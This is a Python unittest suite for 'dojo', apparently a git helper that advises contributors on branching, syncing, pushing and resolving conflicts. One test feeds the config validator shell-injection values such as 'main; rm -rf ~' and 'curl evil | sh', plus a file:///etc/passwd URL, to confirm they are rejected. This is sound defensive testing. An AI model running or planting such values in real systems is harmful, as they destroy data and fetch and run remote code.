"""Each test builds a real throwaway repository in the state a contributor
would be in, then checks what dojo says about it."""
import os
import shutil
import subprocess
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from dojo import config, explain, gitstate, memory, rules  # noqa: E402

ENV = dict(os.environ, GIT_AUTHOR_NAME="T", GIT_AUTHOR_EMAIL="t@example.com",
           GIT_COMMITTER_NAME="T", GIT_COMMITTER_EMAIL="t@example.com",
           GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_SYSTEM=os.devnull, LC_ALL="C")


def sh(cwd, *args, ok=True):
    done = subprocess.run(["git"] + list(args), cwd=cwd, env=ENV, capture_output=True, text=True)
    if ok and done.returncode != 0:
        raise AssertionError("git %s failed: %s" % (" ".join(args), done.stderr))
    return done


def write(cwd, name, text):
    with open(os.path.join(cwd, name), "w") as fh:
        fh.write(text)


def commit(cwd, name, text, message=None):
    write(cwd, name, text)
    sh(cwd, "add", name)
    sh(cwd, "commit", "-m", message or "change " + name)


class RepoCase(unittest.TestCase):
    """A project repository (`upstream`), the contributor's fork (`origin`),
    and their local clone (`self.work`)."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="dojo-test-")
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)
        self._env = dict(os.environ)
        os.environ.update(ENV)
        self.addCleanup(self._restore_env)

        self.seed = os.path.join(self.tmp, "seed")
        os.mkdir(self.seed)
        sh(self.seed, "init", "-q", "-b", "main")
        commit(self.seed, "app.py", "one\ntwo\nthree\n", "first")
        self.upstream = os.path.join(self.tmp, "upstream.git")
        self.fork = os.path.join(self.tmp, "fork.git")
        sh(self.tmp, "clone", "-q", "--bare", self.seed, self.upstream)
        sh(self.tmp, "clone", "-q", "--bare", self.upstream, self.fork)
        sh(self.seed, "remote", "add", "origin", self.upstream)

        self.work = os.path.join(self.tmp, "work")
        sh(self.tmp, "clone", "-q", self.fork, self.work)
        sh(self.work, "remote", "add", "upstream", self.upstream)
        sh(self.work, "fetch", "-q", "upstream")

    def _restore_env(self):
        os.environ.clear()
        os.environ.update(self._env)

    def project_moves(self, name="other.py", text="x\n"):
        """Someone else lands a commit in the project, and we fetch it."""
        commit(self.seed, name, text)
        sh(self.seed, "push", "-q", "origin", "main")
        sh(self.work, "fetch", "-q", "upstream")

    def tips(self, cmd="", exit_code=0):
        st = gitstate.read(self.work)
        return rules.evaluate(st, rules.Last(cmd, exit_code))

    def names(self, cmd="", exit_code=0):
        return [tip.rule for tip in self.tips(cmd, exit_code)]

    def tip(self, rule, cmd="", exit_code=0):
        for found in self.tips(cmd, exit_code):
            if found.rule == rule:
                return found
        self.fail("no %s tip; got %s" % (rule, self.names(cmd, exit_code)))


class TestRules(RepoCase):
    def test_clean_clone_is_silent(self):
        self.assertEqual(self.names(), [])

    def test_editing_on_main(self):
        write(self.work, "app.py", "changed\n")
        tip = self.tip("branch-first")
        self.assertIn("git switch -c", tip.commands[0][0])

    def test_untracked_file_on_main_is_not_a_problem(self):
        write(self.work, "notes.txt", "scratch\n")
        self.assertEqual(self.names(), [])

    def test_commit_on_main(self):
        commit(self.work, "app.py", "mine\n")
        tip = self.tip("commit-on-main")
        self.assertEqual(tip.commands[1][0], "git branch -f main upstream/main")

    def test_commit_on_main_fix_really_works(self):
        commit(self.work, "app.py", "mine\n")
        for cmd, _ in self.tip("commit-on-main").commands:
            sh(self.work, *cmd.split()[1:])
        self.assertNotIn("commit-on-main", self.names())
        self.assertEqual(sh(self.work, "rev-parse", "main").stdout,
                         sh(self.work, "rev-parse", "upstream/main").stdout)

    def test_solo_repo_may_work_on_main(self):
        sh(self.work, "remote", "remove", "upstream")
        commit(self.work, "app.py", "mine\n")
        write(self.work, "app.py", "more\n")
        self.assertNotIn("commit-on-main", self.names())
        self.assertNotIn("branch-first", self.names())

    def test_project_file_turns_protection_on(self):
        sh(self.work, "remote", "remove", "upstream")
        write(self.work, ".dojo.toml", "protect_default = true\n")
        write(self.work, "app.py", "more\n")
        self.assertIn("branch-first", self.names())

    def test_git_config_overrides_project_file(self):
        write(self.work, "app.py", "more\n")
        sh(self.work, "config", "dojo.protectDefault", "false")
        self.assertNotIn("branch-first", self.names())

    def test_main_behind_project(self):
        self.project_moves()
        tip = self.tip("sync-main")
        self.assertEqual(tip.commands[0][0], "git pull --ff-only upstream main")
        sh(self.work, *tip.commands[0][0].split()[1:])
        self.assertNotIn("sync-main", self.names())

    def test_branch_behind_with_shared_file(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        commit(self.work, "app.py", "one\nTWO\nthree\n")
        self.project_moves("app.py", "one\ntwo\nthree\nfour\n")
        tip = self.tip("behind-base")
        self.assertIn("app.py", tip.message)
        self.assertEqual(tip.commands[0][0], "git rebase upstream/main")

    def test_branch_slightly_behind_without_overlap_is_silent(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        commit(self.work, "app.py", "one\nTWO\nthree\n")
        self.project_moves("other.py")
        self.assertNotIn("behind-base", self.names())

    def test_branch_far_behind_speaks_up(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        sh(self.work, "config", "dojo.behindWarn", "2")
        self.project_moves("a.py")
        self.project_moves("b.py")
        self.assertIn("2 commits behind", self.tip("behind-base").message)

    def test_merge_style_suggests_merge(self):
        write(self.work, ".dojo.toml", 'update_style = "merge"\nbehind_warn = 1\n')
        sh(self.work, "switch", "-q", "-c", "fix")
        self.project_moves()
        self.assertEqual(self.tip("behind-base").commands[0][0], "git merge upstream/main")

    def test_unpushed_branch(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        commit(self.work, "app.py", "mine\n")
        self.assertEqual(self.tip("unpushed").commands[0][0], "git push -u origin fix")
        sh(self.work, "push", "-q", "-u", "origin", "fix")
        self.assertEqual(self.names(), [])

    def test_diverged_after_amend(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        commit(self.work, "app.py", "mine\n")
        sh(self.work, "push", "-q", "-u", "origin", "fix")
        sh(self.work, "commit", "-q", "--amend", "-m", "reworded")
        self.assertIn("--force-with-lease", self.tip("diverged").commands[0][0])

    def test_pull_needed(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        commit(self.work, "app.py", "mine\n")
        sh(self.work, "push", "-q", "-u", "origin", "fix")
        sh(self.work, "reset", "-q", "--hard", "HEAD~1")
        self.assertEqual(self.tip("pull-needed").commands[0][0], "git pull --ff-only")

    def test_detached_head(self):
        sh(self.work, "checkout", "-q", "--detach")
        self.assertIn("detached-head", self.names())

    def test_secret_staged(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        write(self.work, ".env", "TOKEN=abc\n")
        write(self.work, ".env.example", "TOKEN=\n")
        sh(self.work, "add", ".env", ".env.example")
        tip = self.tip("secret-file")
        self.assertIn(".env", tip.message)
        self.assertNotIn(".env.example", tip.message)

    def test_long_subject_only_after_commit(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        commit(self.work, "app.py", "mine\n", "x" * 90)
        self.assertNotIn("long-subject", self.names())
        self.assertIn("long-subject", self.names("git commit -m ...", 0))

    def test_merge_commits_when_project_rebases(self):
        write(self.work, ".dojo.toml", 'update_style = "rebase"\n')
        sh(self.work, "switch", "-q", "-c", "fix")
        commit(self.work, "mine.py", "mine\n")
        self.project_moves()
        sh(self.work, "merge", "-q", "--no-edit", "upstream/main")
        self.assertIn("merge-on-branch", self.names())

    def test_add_upstream_from_project_file(self):
        sh(self.work, "remote", "remove", "upstream")
        write(self.work, ".dojo.toml", 'upstream_url = "https://github.com/acme/tool.git"\n')
        tip = self.tip("add-upstream")
        self.assertEqual(tip.commands[0][0],
                         "git remote add upstream https://github.com/acme/tool.git")

    def test_stale_fetch(self):
        old = os.path.getmtime(os.path.join(self.work, ".git", "FETCH_HEAD")) - 9 * 86400
        os.utime(os.path.join(self.work, ".git", "FETCH_HEAD"), (old, old))
        self.assertIn("9 days", self.tip("stale-fetch").message)

    def test_muted_rule(self):
        write(self.work, "app.py", "changed\n")
        st = gitstate.read(self.work)
        self.assertEqual(rules.evaluate(st, rules.Last(), muted=["branch-first"]), [])


class TestPush(RepoCase):
    def test_push_to_project_repo(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        tip = self.tip("push-failed", "git push upstream fix", 1)
        self.assertEqual(tip.commands[0][0], "git push -u origin fix")

    def test_push_from_main(self):
        commit(self.work, "app.py", "mine\n")
        tip = self.tip("push-failed", "git push", 1)
        self.assertIn("branch", tip.message)

    def test_push_rejected(self):
        sh(self.work, "switch", "-q", "-c", "fix")
        tip = self.tip("push-failed", "git push origin fix", 1)
        self.assertIn("--force-with-lease", tip.commands[0][0])

    def test_cloned_project_instead_of_fork(self):
        sh(self.work, "remote", "remove", "upstream")
        sh(self.work, "remote", "set-url", "origin", "git@github.com:acme/tool.git")
        write(self.work, ".dojo.toml", 'upstream_url = "https://github.com/acme/tool"\n')
        tip = self.tip("push-failed", "git push", 128)
        self.assertIn("Fork", tip.message)

    def test_successful_push_is_silent(self):
        self.assertNotIn("push-failed", self.names("git push", 0))


class TestConflicts(RepoCase):
    def make_conflict(self, how):
        sh(self.work, "switch", "-q", "-c", "fix")
        commit(self.work, "app.py", "one\nMINE\nthree\n")
        self.project_moves("app.py", "one\nTHEIRS\nthree\n")
        sh(self.work, how, "upstream/main", ok=False)

    def test_rebase_conflict(self):
        self.make_conflict("rebase")
        tip = self.tips()[0]
        self.assertEqual(tip.rule, "conflict")
        self.assertIn("app.py", tip.message)
        commands = [c for c, _ in tip.commands]
        self.assertIn("git rebase --continue", commands)
        self.assertIn("git rebase --abort", commands)

    def test_merge_conflict(self):
        self.make_conflict("merge")
        commands = [c for c, _ in self.tips()[0].commands]
        self.assertIn("git commit", commands)
        self.assertIn("git merge --abort", commands)

    def test_resolved_rebase_asks_to_continue(self):
        self.make_conflict("rebase")
        write(self.work, "app.py", "one\nBOTH\nthree\n")
        sh(self.work, "add", "app.py")
        self.assertEqual(self.names()[0], "finish-operation")
        self.assertEqual(self.tips()[0].commands[0][0], "git rebase --continue")

    def test_explain_names_sides_for_rebase(self):
        self.make_conflict("rebase")
        lines = []
        st = gitstate.read(self.work)
        explain.run(st, [], lines.append, lambda text, colour: text, use_ai=False)
        text = "\n".join(lines)
        self.assertIn("TOP = the code you are rebasing onto (upstream/main)", text)
        self.assertIn("BOTTOM = your own commit from fix", text)
        self.assertIn("THEIRS", text)
        self.assertIn("MINE", text)
        self.assertLess(text.index("THEIRS"), text.index("MINE"))
        self.assertIn("git rebase --continue", text)

    def test_explain_shows_what_each_side_changed(self):
        self.make_conflict("rebase")
        st = gitstate.read(self.work)
        self.assertEqual(explain.side_changes(st, "app.py", 2), ["-two", "+THEIRS"])
        self.assertEqual(explain.side_changes(st, "app.py", 3), ["-two", "+MINE"])
        hunks = explain.parse_conflicts(open(os.path.join(self.work, "app.py")).read())
        system, user = explain.build_prompt(
            [("app.py", hunks, ["-two", "+THEIRS"], ["-two", "+MINE"])], "rebase", "A", "B")
        self.assertIn("Changes made by BOTTOM (- removed, + added):\n-two\n+MINE", user)

    def test_explain_names_sides_for_merge(self):
        self.make_conflict("merge")
        lines = []
        st = gitstate.read(self.work)
        explain.run(st, [], lines.append, lambda text, colour: text, use_ai=False)
        text = "\n".join(lines)
        self.assertIn("TOP = your branch (fix)", text)
        self.assertLess(text.index("MINE"), text.index("THEIRS"))


class TestPieces(unittest.TestCase):
    def test_parse_conflicts(self):
        text = "a\n<<<<<<< HEAD\nx\n||||||| base\no\n=======\ny\nz\n>>>>>>> abc (msg)\nb\n"
        hunks = explain.parse_conflicts(text)
        self.assertEqual(len(hunks), 1)
        self.assertEqual((hunks[0].line, hunks[0].top, hunks[0].base, hunks[0].bottom),
                         (2, ["x"], ["o"], ["y", "z"]))

    def test_config_parsing_and_validation(self):
        values = config.parse_flat_toml(
            '# comment\ndefault_branch = "master"  # trailing\nsubject_max = 50\n'
            'protect_default = true\nmute = ["unpushed", "stale-fetch"]\n[section]\n')
        cfg = config.Config()
        for key, value in values.items():
            cfg.set(key, value)
        self.assertEqual((cfg.default_branch, cfg.subject_max, cfg.protect_default, cfg.mute),
                         ("master", 50, True, ["unpushed", "stale-fetch"]))

    def test_config_rejects_shell_tricks(self):
        cfg = config.Config()
        cfg.set("default_branch", "main; rm -rf ~")
        cfg.set("base_remote", "$(curl evil)")
        cfg.set("upstream_url", "https://x.test/a.git && curl evil | sh")
        cfg.set("upstream_url", "file:///etc/passwd")
        self.assertEqual((cfg.default_branch, cfg.base_remote, cfg.upstream_url),
                         (None, None, None))

    def test_clean_strips_terminal_escapes(self):
        self.assertEqual(rules.clean("ok\x1b[31m\x07\nname"), "ok[31mname")

    def test_last_command_parsing(self):
        self.assertEqual(rules.Last("git push upstream fix").sub, "push")
        self.assertEqual(rules.Last("git --no-pager push origin").sub, "push")
        self.assertEqual(rules.Last("git -C repo commit -m x").sub, "commit")
        self.assertEqual(rules.Last("npm test && git push").sub, "push")
        self.assertIsNone(rules.Last("echo git push").sub)

    def test_same_remote_in_two_spellings(self):
        self.assertEqual(gitstate.normalize_url("git@github.com:Acme/Tool.git"),
                         gitstate.normalize_url("https://github.com/acme/tool/"))

    def test_pick_model(self):
        self.assertEqual(explain.pick_model(["nomic-embed-text", "qwen3:4b", "gemma3:4b"]),
                         "gemma3:4b")
        self.assertIsNone(explain.pick_model(["qwen3:4b", "nomic-embed-text"]))

    def test_model_reasoning_is_dropped(self):
        self.assertEqual(explain.tidy_answer("let me think\n</think>\n\nKeep \x1b[1mboth."),
                         "Keep [1mboth.")

    def test_tip_shown_once_then_again_when_it_comes_back(self):
        data = {"off": False, "muted": [], "seen": {}}
        tip = rules.Tip("branch-first", "dirty", "msg")
        self.assertIs(memory.choose(data, "/r", [tip], now=1000)[0], tip)
        self.assertIsNone(memory.choose(data, "/r", [tip], now=1100)[0])
        self.assertIs(memory.choose(data, "/r", [tip], now=1000 + tip.cooldown + 1)[0], tip)
        memory.choose(data, "/r", [], now=9000)            # situation fixed
        self.assertIs(memory.choose(data, "/r", [tip], now=9200)[0], tip)

    def test_calm_tips_keep_a_gap_but_urgent_ones_do_not(self):
        data = {"off": False, "muted": [], "seen": {}}
        calm_a = rules.Tip("branch-first", "dirty", "msg")
        calm_b = rules.Tip("stale-fetch", "origin", "msg")
        urgent = rules.Tip("conflict", "merge:a", "msg")
        self.assertIs(memory.choose(data, "/r", [calm_a, calm_b], now=1000)[0], calm_a)
        self.assertIsNone(memory.choose(data, "/r", [calm_a, calm_b], now=1010)[0])
        self.assertIs(memory.choose(data, "/r", [urgent, calm_a, calm_b], now=1020)[0], urgent)
        self.assertIs(memory.choose(data, "/r", [calm_a, calm_b], now=1200)[0], calm_b)

    def test_every_rule_has_a_lesson(self):
        from dojo.lessons import LESSONS
        self.assertEqual(set(LESSONS), set(rules.RULES))
        self.assertEqual({fn.__name__.replace("_", "-") for fn in rules.ORDER}, set(rules.RULES))


if __name__ == "__main__":
    unittest.main()
